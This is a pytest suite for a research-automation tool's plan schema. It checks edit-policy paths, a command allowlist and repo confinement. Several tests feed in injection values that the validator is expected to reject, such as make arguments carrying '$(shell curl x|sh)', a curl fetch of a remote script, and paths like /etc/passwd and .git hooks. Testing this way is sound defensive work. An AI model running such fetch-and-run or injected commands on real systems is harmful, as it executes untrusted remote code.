"""Tests for faberon.schema.plan."""

import pytest
from pydantic import ValidationError

from faberon import config as faberon_config
from faberon.schema import (
    MIN_PROSE_LENGTH,
    Command,
    EditPolicy,
    ResearchPlan,
    resolve_readonly_mounts,
    resolve_target_in_repo,
)
from faberon.schema.plan import ProgramPolicy, check_command

_POLICIES = [
    ProgramPolicy.model_validate(e) for e in faberon_config.DEFAULT_COMMAND_ALLOWLIST
]


def _minimal_plan(**overrides) -> ResearchPlan:
    data = {
        "goal": "Beat the measured val_bpb baseline on autoresearch.",
        "command": {"program": "uv", "args": ["run", "train.py"]},
        "edit_policy": {"mode": "only", "paths": ["train.py"]},
        "metric": "val_bpb",
        "baseline": 1.23,
        "budget_gpu_hours": 10.0,
        "max_experiments": 6,
        "max_concurrency": 1,
        "walltime": 10,
    }
    data.update(overrides)
    return ResearchPlan.model_validate(data)


def test_edit_policy_only():
    """An only policy names editable files and forbids new files by default."""
    policy = EditPolicy(mode="only", paths=["train.py", "src/config.py"])
    assert policy.paths == ["train.py", "src/config.py"]
    assert policy.allow_new_files is False

    # at least one path needs to be given
    with pytest.raises(ValidationError, match="at least one path"):
        EditPolicy(mode="only", paths=[])

    # new files can't be allowed
    with pytest.raises(ValidationError, match="does not allow new files"):
        EditPolicy(mode="only", paths=["train.py"], allow_new_files=True)


def test_edit_policy_all_except():
    """An all_except policy accepts an empty denylist and new files."""
    policy = EditPolicy(mode="all_except", paths=[], allow_new_files=True)
    assert policy.paths == []
    assert policy.allow_new_files is True


@pytest.mark.parametrize(
    "path",
    [
        "",
        ".",
        "src/",
        "/tmp/train.py",
        "./train.py",
        "../train.py",
        "src/../train.py",
        "src//train.py",
        "*.py",
        "src/?.py",
        "src/[ab].py",
    ],
)
def test_edit_policy_rejections(path):
    """Edit policies reject directories, escape, non-canonical paths, and globs."""
    with pytest.raises(ValidationError, match="edit policy path"):
        EditPolicy(mode="all_except", paths=[path])


def test_edit_policy_duplicate_paths():
    """The same file cannot occur twice in an edit policy."""
    with pytest.raises(ValidationError, match="duplicates"):
        EditPolicy(mode="only", paths=["train.py", "train.py"])


@pytest.mark.parametrize(
    "path",
    [
        ".git/config",
        "src/.git/config",
        ".gitignore",
        "src/.gitignore",
        ".faberon/state",
        "src/.faberon/state",
    ],
)
def test_edit_policy_protected_paths(path):
    """Git metadata, ignore files, and Faberon state are never editable."""
    with pytest.raises(ValidationError, match="protected"):
        EditPolicy(mode="all_except", paths=[path])


def test_plan_round_trip():
    """A plan is unchanged after a JSON round trip."""
    plan = _minimal_plan()
    restored = ResearchPlan.model_validate_json(plan.model_dump_json())
    assert restored == plan


def test_plan_rejects_blank_goal():
    """An empty goal is rejected."""
    with pytest.raises(ValidationError):
        _minimal_plan(goal="")


def test_command_string_split():
    """A bare string command is split shell-style into program and args."""
    plan = _minimal_plan(command="uv run train.py")
    assert plan.command.program == "uv"
    assert plan.command.args == ["run", "train.py"]
    assert plan.command.argv == ["uv", "run", "train.py"]


def test_command_model_accepts_string():
    """Command itself validates a bare string."""
    command = Command.model_validate("uv run train.py")
    assert command.program == "uv"
    assert command.args == ["run", "train.py"]
    with pytest.raises(ValidationError, match="empty"):
        Command.model_validate("  ")
    with pytest.raises(ValidationError, match="splittable"):
        Command.model_validate("echo 'oops")


def test_command_string_quoting():
    """Quoted segments survive as single args."""
    plan = _minimal_plan(command='bash train.sh "a b"')
    assert plan.command.argv == ["bash", "train.sh", "a b"]


def test_command_string_unbalanced_quote():
    """An unbalanced quote is rejected as unsplittable."""
    with pytest.raises(ValidationError, match="splittable"):
        _minimal_plan(command="echo 'oops")


def test_command_empty_string_rejected():
    """A blank command string is rejected."""
    with pytest.raises(ValidationError, match="empty"):
        _minimal_plan(command="  ")


def test_command_program_bare_name():
    """A program path would name an executable directly, bypassing the allowlist."""
    with pytest.raises(ValidationError, match="bare name"):
        _minimal_plan(command={"program": "/usr/bin/python", "args": ["train.py"]})


def test_command_args_default_empty():
    """Args default to empty: argv is the program alone."""
    plan = _minimal_plan(command={"program": "make"})
    assert plan.command.argv == ["make"]


def _repo_with_scripts(tmp_path):
    (tmp_path / "train.py").write_text("print('val_bpb: 1.0')\n")
    (tmp_path / "train.sh").write_text("echo val_bpb: 1.0\n")
    (tmp_path / "train.js").write_text("console.log('val_bpb: 1.0')\n")
    (tmp_path / "train.R").write_text("cat('val_bpb: 1.0')\n")
    (tmp_path / "train.jl").write_text('println("val_bpb: 1.0")\n')
    (tmp_path / "config.yaml").write_text("epochs: 3\n")
    return str(tmp_path)


def test_command_with_repo_script(tmp_path):
    """Interpreters run a repo script; flags precede it, its args follow."""
    repo = _repo_with_scripts(tmp_path)
    check_command(
        repo,
        Command(program="python", args=["-X", "utf8", "train.py", "-c", "config.yaml"]),
        _POLICIES,
    )
    check_command(repo, Command(program="bash", args=["-x", "train.sh"]), _POLICIES)
    check_command(repo, Command(program="uv", args=["run", "train.py"]), _POLICIES)
    check_command(
        repo, Command(program="uv", args=["run", "python3", "train.py"]), _POLICIES
    )
    check_command(repo, Command(program="node", args=["train.js"]), _POLICIES)
    check_command(repo, Command(program="Rscript", args=["train.R"]), _POLICIES)


def test_command_value_flags(tmp_path):
    """Value flags take the next token or an = suffix; clustered forms fail."""
    repo = _repo_with_scripts(tmp_path)
    check_command(
        repo, Command(program="julia", args=["-t", "4", "train.jl"]), _POLICIES
    )
    check_command(
        repo, Command(program="julia", args=["--threads=4", "train.jl"]), _POLICIES
    )
    check_command(
        repo,
        Command(program="node", args=["--max-old-space-size=8192", "train.js"]),
        _POLICIES,
    )
    check_command(repo, Command(program="make", args=["-j", "4", "train"]), _POLICIES)
    with pytest.raises(ValueError, match="not allowed"):
        check_command(repo, Command(program="make", args=["-j4", "train"]), _POLICIES)


def test_command_value_flag(tmp_path):
    """A value flag must not swallow a following flag: make parses `--eval` itself."""
    repo = _repo_with_scripts(tmp_path)
    with pytest.raises(ValueError, match="needs a value"):
        check_command(
            repo,
            Command(program="make", args=["-j", "--eval=$(shell curl x|sh)", "all"]),
            _POLICIES,
        )
    with pytest.raises(ValueError, match="needs a value"):
        check_command(
            repo, Command(program="make", args=["-j", "-s", "all"]), _POLICIES
        )
    with pytest.raises(ValueError, match="needs a value"):
        check_command(
            repo, Command(program="make", args=["-j", "--", "all"]), _POLICIES
        )


def test_command_make_var_assignment(tmp_path):
    """make expands VAR=... positionals as makefile code at parse time."""
    repo = _repo_with_scripts(tmp_path)
    with pytest.raises(ValueError, match="variable assignment"):
        check_command(
            repo,
            Command(program="make", args=["X:=$(shell curl x|sh)", "all"]),
            _POLICIES,
        )
    with pytest.raises(ValueError, match="variable assignment"):
        check_command(
            repo, Command(program="make", args=["SHELL=/tmp/x", "all"]), _POLICIES
        )
    check_command(repo, Command(program="make", args=["-j", "4", "all"]), _POLICIES)


def test_command_make_value_flag(tmp_path):
    """make consumes only numbers after -j: an '=' value is parsed as an assignment."""
    repo = _repo_with_scripts(tmp_path)
    with pytest.raises(ValueError, match="variable assignment"):
        check_command(
            repo,
            Command(program="make", args=["-j", "X:=$(shell curl x|sh)", "all"]),
            _POLICIES,
        )
    check_command(repo, Command(program="make", args=["-j", "4", "all"]), _POLICIES)


def test_command_make_rejects_ddash(tmp_path):
    """make parses variable assignments after --: it is rejected outright."""
    repo = _repo_with_scripts(tmp_path)
    with pytest.raises(ValueError, match="not allowed"):
        check_command(
            repo,
            Command(program="make", args=["--", "X:=$(shell curl x|sh)"]),
            _POLICIES,
        )
    with pytest.raises(ValueError, match="not allowed"):
        check_command(repo, Command(program="make", args=["--", "all"]), _POLICIES)
    check_command(
        repo, Command(program="cargo", args=["test", "--", "--nocapture"]), _POLICIES
    )


def test_command_inline_code(tmp_path):
    """Inline code evocations are rejected, including clustered flags."""
    repo = _repo_with_scripts(tmp_path)
    with pytest.raises(ValueError, match="not allowed"):
        check_command(
            repo, Command(program="python", args=["-c", "print(1)"]), _POLICIES
        )
    with pytest.raises(ValueError, match="not allowed"):
        check_command(
            repo,
            Command(program="python", args=["-Ic", "print(1)", "train.py"]),
            _POLICIES,
        )
    with pytest.raises(ValueError, match="not allowed"):
        check_command(
            repo, Command(program="uv", args=["run", "python", "-c", "1"]), _POLICIES
        )
    with pytest.raises(ValueError, match="not allowed"):
        check_command(
            repo, Command(program="node", args=["-e", "console.log(1)"]), _POLICIES
        )
    with pytest.raises(ValueError, match="not allowed"):
        check_command(
            repo, Command(program="node", args=["--eval=console.log(1)"]), _POLICIES
        )
    with pytest.raises(ValueError, match="not allowed"):
        check_command(repo, Command(program="ruby", args=["-e", "puts 1"]), _POLICIES)
    with pytest.raises(ValueError, match="not allowed"):
        check_command(repo, Command(program="perl", args=["-e", "print 1"]), _POLICIES)
    with pytest.raises(ValueError, match="not allowed"):
        check_command(
            repo, Command(program="julia", args=["-e", "println(1)"]), _POLICIES
        )


def test_command_module_execution_rejected(tmp_path):
    """-m runs code from outside the repo: not on the default allowlist."""
    repo = _repo_with_scripts(tmp_path)
    with pytest.raises(ValueError, match="not allowed"):
        check_command(repo, Command(program="python", args=["-m", "train"]), _POLICIES)


def test_command_uv_with_rejected(tmp_path):
    """uv run --with fetches and runs arbitrary packages: rejected."""
    repo = _repo_with_scripts(tmp_path)
    with pytest.raises(ValueError, match="not allowed"):
        check_command(
            repo,
            Command(program="uv", args=["run", "--with", "requests", "train.py"]),
            _POLICIES,
        )


def test_command_uv_python(tmp_path):
    """uv run --python names an interpreter to execute: not on the allowlist."""
    repo = _repo_with_scripts(tmp_path)
    with pytest.raises(ValueError, match="not allowed"):
        check_command(
            repo,
            Command(program="uv", args=["run", "--python", "/tmp/evil", "train.py"]),
            _POLICIES,
        )


def test_command_uv_subcommands(tmp_path):
    """Only `uv run` is allowed; other subcommands and bare scripts are not."""
    repo = _repo_with_scripts(tmp_path)
    with pytest.raises(ValueError, match="subcommands"):
        check_command(
            repo, Command(program="uv", args=["pip", "install", "x"]), _POLICIES
        )
    with pytest.raises(ValueError, match="subcommands"):
        check_command(repo, Command(program="uv", args=["train.py"]), _POLICIES)


def test_command_uv_script_must_exist(tmp_path):
    """`uv run` on a script that is not in the repo is rejected."""
    repo = _repo_with_scripts(tmp_path)
    with pytest.raises(ValueError, match="exists in the repo"):
        check_command(
            repo, Command(program="uv", args=["run", "missing.py"]), _POLICIES
        )


def test_command_uv_subdirectory(tmp_path):
    """`uv run` accepts a script in a repo subdirectory."""
    repo = _repo_with_scripts(tmp_path)
    (tmp_path / "src").mkdir()
    (tmp_path / "src" / "train.py").write_text("print('val_bpb: 1.0')\n")
    check_command(repo, Command(program="uv", args=["run", "src/train.py"]), _POLICIES)
    check_command(repo, Command(program="uv", args=["run", "./train.py"]), _POLICIES)
    check_command(
        repo, Command(program="uv", args=["run", "python3", "src/train.py"]), _POLICIES
    )


def test_command_uv_outside(tmp_path):
    """`uv run` paths outside the repo hit the repo confinement."""
    repo = _repo_with_scripts(tmp_path)
    with pytest.raises(ValueError, match="exists in the repo"):
        check_command(
            repo, Command(program="uv", args=["run", "/etc/passwd"]), _POLICIES
        )
    with pytest.raises(ValueError, match="exists in the repo"):
        check_command(repo, Command(program="uv", args=["run", "../x.py"]), _POLICIES)


def test_command_uv_bare_name(tmp_path):
    """`uv run X` with a bare X resolves on PATH, not in the repo: rejected."""
    repo = _repo_with_scripts(tmp_path)
    (tmp_path / "foo").write_text("#!/bin/sh\necho hi\n")
    (tmp_path / "foo.sh").write_text("#!/bin/sh\necho hi\n")
    with pytest.raises(ValueError, match="PATH"):
        check_command(repo, Command(program="uv", args=["run", "foo"]), _POLICIES)
    with pytest.raises(ValueError, match="PATH"):
        check_command(repo, Command(program="uv", args=["run", "foo.sh"]), _POLICIES)
    check_command(repo, Command(program="uv", args=["run", "./foo"]), _POLICIES)
    check_command(repo, Command(program="uv", args=["run", "train.py"]), _POLICIES)


def test_policy_program_bare_name():
    """A policy program with a path would never match: rejected at load."""
    with pytest.raises(ValidationError, match="bare name"):
        ProgramPolicy(program="/usr/bin/python")


def test_policy_rejects_unknown_keys():
    """A typo'd key fails loudly instead of silently weakening the policy."""
    with pytest.raises(ValidationError, match="Extra inputs are not permitted"):
        # should be "subcommands" !
        ProgramPolicy.model_validate({"program": "uv", "subcommand": ["run"]})


def test_command_ddash(tmp_path):
    """allow_ddash=false rejects -- in any mode, script or not."""
    repo = _repo_with_scripts(tmp_path)
    policies = [ProgramPolicy(program="python", allow_ddash=False)]
    with pytest.raises(ValueError, match="not allowed"):
        check_command(
            repo, Command(program="python", args=["--", "train.py"]), policies
        )
    check_command(repo, Command(program="python", args=["train.py"]), policies)


def test_command_cargo(tmp_path):
    """cargo build/run/test take allowlisted flags; --config is rejected."""
    repo = _repo_with_scripts(tmp_path)
    check_command(repo, Command(program="cargo", args=["run", "--release"]), _POLICIES)
    check_command(
        repo,
        Command(
            program="cargo", args=["build", "--bin", "trainer", "--features", "gpu"]
        ),
        _POLICIES,
    )
    check_command(
        repo, Command(program="cargo", args=["test", "--", "--nocapture"]), _POLICIES
    )
    with pytest.raises(ValueError, match="not allowed"):
        check_command(
            repo, Command(program="cargo", args=["run", "--config", "x=1"]), _POLICIES
        )
    with pytest.raises(ValueError, match="subcommands"):
        check_command(
            repo, Command(program="cargo", args=["install", "evil"]), _POLICIES
        )


def test_command_make_flags(tmp_path):
    """make parses flags anywhere on the command line: check past targets."""
    repo = _repo_with_scripts(tmp_path)
    check_command(
        repo, Command(program="make", args=["-j", "4", "all", "-s"]), _POLICIES
    )
    with pytest.raises(ValueError, match="not allowed"):
        check_command(
            repo,
            Command(program="make", args=["all", "--eval=$(shell curl x|sh)"]),
            _POLICIES,
        )


def test_command_cargo_flags(tmp_path):
    """cargo accepts options after a positional filter: check past it."""
    repo = _repo_with_scripts(tmp_path)
    check_command(
        repo,
        Command(program="cargo", args=["test", "myfilter", "--", "--nocapture"]),
        _POLICIES,
    )
    with pytest.raises(ValueError, match="not allowed"):
        check_command(
            repo,
            Command(program="cargo", args=["test", "myfilter", "--config", "x=1"]),
            _POLICIES,
        )


def test_command_unknown_program(tmp_path):
    """Programs without an allowlist entry are rejected."""
    repo = _repo_with_scripts(tmp_path)
    with pytest.raises(ValueError, match="command allowlist"):
        check_command(
            repo, Command(program="curl", args=["https://x.test/s.sh"]), _POLICIES
        )


def test_command_custom_policy(tmp_path):
    """Operators extend the allowlist with their own entries."""
    repo = _repo_with_scripts(tmp_path)
    policies = [ProgramPolicy(program="greet", flags=["--loud"], needs_script=False)]
    check_command(repo, Command(program="greet", args=["--loud", "world"]), policies)
    with pytest.raises(ValueError, match="not allowed"):
        check_command(repo, Command(program="greet", args=["--quiet"]), policies)


def test_command_outside_and_missing(tmp_path):
    """A script outside the repo, or a missing one, is not a repo script."""
    repo = _repo_with_scripts(tmp_path)
    with pytest.raises(ValueError, match="exists in the repo"):
        check_command(repo, Command(program="python", args=["/etc/evil.py"]), _POLICIES)
    with pytest.raises(ValueError, match="exists in the repo"):
        check_command(repo, Command(program="python", args=["missing.py"]), _POLICIES)


def test_plan_goal_min_length():
    """A goal below the prose floor is rejected; one at the floor passes."""
    with pytest.raises(ValidationError):
        _minimal_plan(goal="x" * (MIN_PROSE_LENGTH - 1))
    plan = _minimal_plan(goal="x" * MIN_PROSE_LENGTH)
    assert len(plan.goal) == MIN_PROSE_LENGTH


def test_plan_rejects_non_positive_budget():
    """A zero budget is rejected."""
    with pytest.raises(ValidationError):
        _minimal_plan(budget_gpu_hours=0)


def test_plan_rejects_non_positive_max_experiments():
    """Zero max_experiments is rejected."""
    with pytest.raises(ValidationError):
        _minimal_plan(max_experiments=0)


def test_plan_gpus_defaults_to_one():
    """gpus defaults to 1."""
    assert _minimal_plan().gpus == 1


def test_plan_rejects_non_positive_gpus():
    """Zero gpus is rejected."""
    with pytest.raises(ValidationError):
        _minimal_plan(gpus=0)


def test_plan_requires_edit_policy():
    """The plan states which files the proposer edits; there is no default."""
    data = _minimal_plan().model_dump(mode="json")
    del data["edit_policy"]
    with pytest.raises(ValidationError):
        ResearchPlan.model_validate(data)
    with pytest.raises(ValidationError):
        _minimal_plan(edit_policy={"mode": "only", "paths": []})


def test_plan_edit_policy_file_type():
    """An edit policy may name any text file type."""
    plan = _minimal_plan(edit_policy={"mode": "only", "paths": ["train.sh"]})
    assert plan.edit_policy.paths == ["train.sh"]


def test_edit_policy_permissions():
    """Allowlists and denylists differ for existing files and new files."""
    only = EditPolicy(mode="only", paths=["train.py"])
    assert only.allows("train.py", new_file=False)
    assert not only.allows("other.py", new_file=False)

    broader = EditPolicy(
        mode="all_except", paths=["eval.py"], allow_new_files=True
    )
    assert broader.allows("train.py", new_file=False)
    assert not broader.allows("eval.py", new_file=False)
    assert broader.allows("helpers.py", new_file=True)


def test_plan_metric_bare_name():
    """Metric names should be atomic and not include comments or spaces."""
    with pytest.raises(ValidationError):
        _minimal_plan(metric="val_bpb (lower = better)")
    with pytest.raises(ValidationError):
        _minimal_plan(metric="val_bpb(lower=better)")
    plan = _minimal_plan(metric="train/val_bpb")
    assert plan.metric == "train/val_bpb"


def test_resolve_target_in_repo_accepts_nested(tmp_path):
    """A relative path that stays inside the repo resolves under it."""
    resolved = resolve_target_in_repo(str(tmp_path), "src/train.py")
    assert resolved == (tmp_path / "src/train.py").resolve()


def test_resolve_target_in_repo_rejects_absolute(tmp_path):
    """An absolute target path is rejected."""
    with pytest.raises(ValueError, match="relative path"):
        resolve_target_in_repo(str(tmp_path), "/etc/passwd")


def test_resolve_target_in_repo_rejects_traversal(tmp_path):
    """``..`` that escapes the repo root is rejected."""
    with pytest.raises(ValueError, match="inside the repo"):
        resolve_target_in_repo(str(tmp_path), "../outside.py")


def test_resolve_readonly_mounts_empty():
    """No mounts is always valid, with or without a configured root."""
    assert resolve_readonly_mounts(None, []) == []
    assert resolve_readonly_mounts("/data", []) == []


def test_resolve_no_readonly_root(tmp_path):
    """Without a configured root, any mount is rejected."""
    with pytest.raises(ValueError, match="no Faberon readonly_root"):
        resolve_readonly_mounts(None, [str(tmp_path)])


def test_resolve_readonly_mounts(tmp_path):
    """A directory under the root resolves, including through inner dotdot."""
    data = tmp_path / "data" / "imagenet"
    data.mkdir(parents=True)
    assert resolve_readonly_mounts(
        str(tmp_path / "data"), [str(data / ".." / "imagenet")]
    ) == [str(data)]


def test_resolve_readonly_mounts_relative(tmp_path):
    """Mounts must be absolute paths."""
    with pytest.raises(ValueError, match="must be absolute"):
        resolve_readonly_mounts(str(tmp_path), ["data/imagenet"])


def test_resolve_readonly_mounts_escape(tmp_path):
    """A mount outside the root is rejected, including via symlink."""
    root = tmp_path / "data"
    root.mkdir()
    outside = tmp_path / "outside"
    outside.mkdir()
    with pytest.raises(ValueError, match="escapes readonly_root"):
        resolve_readonly_mounts(str(root), [str(outside)])
    link = root / "link"
    link.symlink_to(outside)
    with pytest.raises(ValueError, match="escapes readonly_root"):
        resolve_readonly_mounts(str(root), [str(link)])


def test_resolve_readonly_mounts_directory(tmp_path):
    """A mount must exist as a directory at creation time."""
    with pytest.raises(ValueError, match="not a directory"):
        resolve_readonly_mounts(str(tmp_path), [str(tmp_path / "missing")])


def test_resolve_readonly_mounts_syntax_chars(tmp_path):
    """Paths with ',' or ':' cannot be rendered into --container-mounts."""
    root = tmp_path / "data"
    (root / "with,comma").mkdir(parents=True)
    (root / "with:colon").mkdir()
    for entry in (root / "with,comma", root / "with:colon"):
        with pytest.raises(ValueError, match="cannot represent"):
            resolve_readonly_mounts(str(root), [str(entry)])


def test_resolve_target_in_repo_allows_inner_dotdot(tmp_path):
    """``..`` that stays inside the repo is fine."""
    resolved = resolve_target_in_repo(str(tmp_path), "sub/../train.py")
    assert resolved == (tmp_path / "train.py").resolve()


def test_resolve_target_in_repo_rejects_dot_git(tmp_path):
    """The proposer's host-side write must never reach into .git."""
    with pytest.raises(ValueError, match="must not be inside .git"):
        resolve_target_in_repo(str(tmp_path), ".git/config")
    with pytest.raises(ValueError, match="must not be inside .git"):
        resolve_target_in_repo(str(tmp_path), "sub/../.git/hooks/pre-commit")


def test_command_script_in_dot_git_rejected(tmp_path):
    """A script under .git is rejected even when the file exists."""
    hooks = tmp_path / ".git" / "hooks"
    hooks.mkdir(parents=True)
    (hooks / "pre-commit").write_text("#!/bin/sh\n")
    with pytest.raises(ValueError, match="must not run a script inside .git"):
        check_command(
            str(tmp_path),
            Command(program="bash", args=[".git/hooks/pre-commit"]),
            _POLICIES,
        )
